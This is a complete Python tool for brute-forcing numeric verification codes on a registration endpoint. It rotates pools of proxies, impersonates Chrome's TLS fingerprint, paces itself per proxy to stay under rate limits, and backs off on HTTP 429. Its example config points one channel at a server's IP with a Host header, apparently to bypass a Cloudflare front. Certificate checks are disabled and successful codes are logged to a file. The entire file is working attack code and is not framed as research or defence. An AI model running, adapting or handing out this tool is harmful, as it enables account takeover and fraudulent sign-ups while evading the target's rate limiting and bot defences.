#!/usr/bin/env python3
"""Paced multi-channel quota sweeper.

One worker thread per (proxy, channel); each thread self-paces to its channel's
per-minute budget and backs off adaptively on 429. Body-first classification so a
proxy returning HTML/phpinfo can never register as a hit.

Usage:
    python3 paced_sweeper.py config.json

Config:
{
  "channels": [
    {"name": "cf",     "url": "https://host/api/register",
     "headers": {"User-Agent": "..."}, "per_min": 18, "proxies": "live.json"},
    {"name": "origin", "url": "https://1.2.3.4/api/x/register",
     "headers": {"Host": "host", "User-Agent": "..."}, "per_min": 8, "proxies": "live.json"}
  ],
  "body": {"username": "...", "code": "{{CODE}}", "password": "..."},
  "codes_file": "hot.txt",
  "rand": true,
  "rand_width": 6,
  "stop": {"expired": "SMS_REJECT_TEXT", "bad": "BAD_CODE_TEXT"},
  "hit": {"status": 200, "json_path": "code", "json_value": 200},
  "max_seconds": 420,
  "exp_stop": 5
}
Proxy lists are JSON arrays of "ip:port" / "scheme://ip:port".
"""
import json
import os
import random
import sys
import threading
import time

import curl_cffi.requests as requests

CFG = json.load(open(sys.argv[1]))
lock = threading.Lock()
stop = threading.Event()
stats = {"n": 0, "bad": 0, "exp": 0, "lim": 0, "err": 0, "oth": 0, "hit": None}


def load_pool(spec):
    data = json.load(open(spec))
    if isinstance(data, dict):
        data = list(data.keys())
    out = []
    for p in data:
        p = str(p).strip()
        if not p.startswith(("http://", "https://", "socks4://", "socks5://")):
            p = "http://" + p
        out.append(p)
    return out


codes = []
if CFG.get("codes_file") and os.path.exists(CFG["codes_file"]):
    codes = [l.strip() for l in open(CFG["codes_file"]) if l.strip()]
    random.shuffle(codes)
cursor = [0]


def next_code():
    with lock:
        if codes:
            return codes.pop(0)
        if CFG.get("rand"):
            w = int(CFG.get("rand_width", 6))
            return f"{random.randint(0, 10 ** w - 1):0{w}d}"
        cursor[0] += 1
        return f"{cursor[0]:06d}"


def body_for(code):
    return {k: (v.replace("{{CODE}}", code) if isinstance(v, str) else v)
            for k, v in CFG["body"].items()}


def classify(r):
    if r.status_code == 429:
        return "lim"
    try:
        j = r.json()
    except Exception:
        return "oth"                      # HTML / phpinfo / proxy page -> never a hit
    s = json.dumps(j, ensure_ascii=False)
    st = CFG.get("stop", {})
    if st.get("expired") and st["expired"] in s:
        return "exp"
    if st.get("bad") and st["bad"] in s:
        return "bad"
    hit = CFG.get("hit", {})
    ok = r.status_code == hit.get("status", 200)
    if ok and hit.get("json_path"):
        ok = j.get(hit["json_path"]) == hit.get("json_value")
    return "HIT" if ok else "oth"


def worker(proxy, ch):
    sess = requests.Session()
    base_gap = 60.0 / float(ch.get("per_min", 18))
    gap = base_gap
    fails = 0
    while not stop.is_set():
        code = next_code()
        t0 = time.time()
        try:
            r = sess.post(ch["url"], json=body_for(code), headers=ch.get("headers", {}),
                          proxies={"http": proxy, "https": proxy},
                          impersonate=ch.get("impersonate", "chrome120"),
                          timeout=ch.get("timeout", 20), verify=False)
            k = classify(r)
        except Exception:
            k = "err"
        with lock:
            stats[k] = stats.get(k, 0) + 1
            stats["n"] += 1
            if k == "HIT":
                stats["hit"] = code
                with open("HIT.txt", "a") as f:
                    f.write(f"{code}\t{proxy}\t{ch['name']}\n")
                print(f"*** HIT {code} via {ch['name']} {proxy} ***", flush=True)
                stop.set()
            if k == "exp" and stats["exp"] >= int(CFG.get("exp_stop", 5)):
                stop.set()
        fails = fails + 1 if k in ("err", "oth") else 0
        if fails >= int(ch.get("kill_after", 5)):
            return
        gap = min(gap * 1.6, base_gap * 4) if k == "lim" else max(base_gap, gap * 0.97)
        el = time.time() - t0
        if el < gap:
            time.sleep(gap - el)


def main():
    for ch in CFG["channels"]:
        pool = load_pool(ch["proxies"])
        print(f"[{ch['name']}] {len(pool)} proxies @ {ch.get('per_min', 18)}/min -> {ch['url']}", flush=True)
        for p in pool:
            threading.Thread(target=worker, args=(p, ch), daemon=True).start()
    t0 = time.time()
    while not stop.is_set() and time.time() - t0 < CFG.get("max_seconds", 420):
        time.sleep(10)
        with lock:
            s = dict(stats)
        print(f"[{int(time.time()-t0)}s] n={s['n']} bad={s['bad']} exp={s['exp']} "
              f"lim={s['lim']} err={s['err']} oth={s['oth']} hit={s['hit']}", flush=True)
        if s["exp"] >= int(CFG.get("exp_stop", 5)):
            break
    stop.set()
    print(json.dumps(stats), flush=True)


if __name__ == "__main__":
    main()
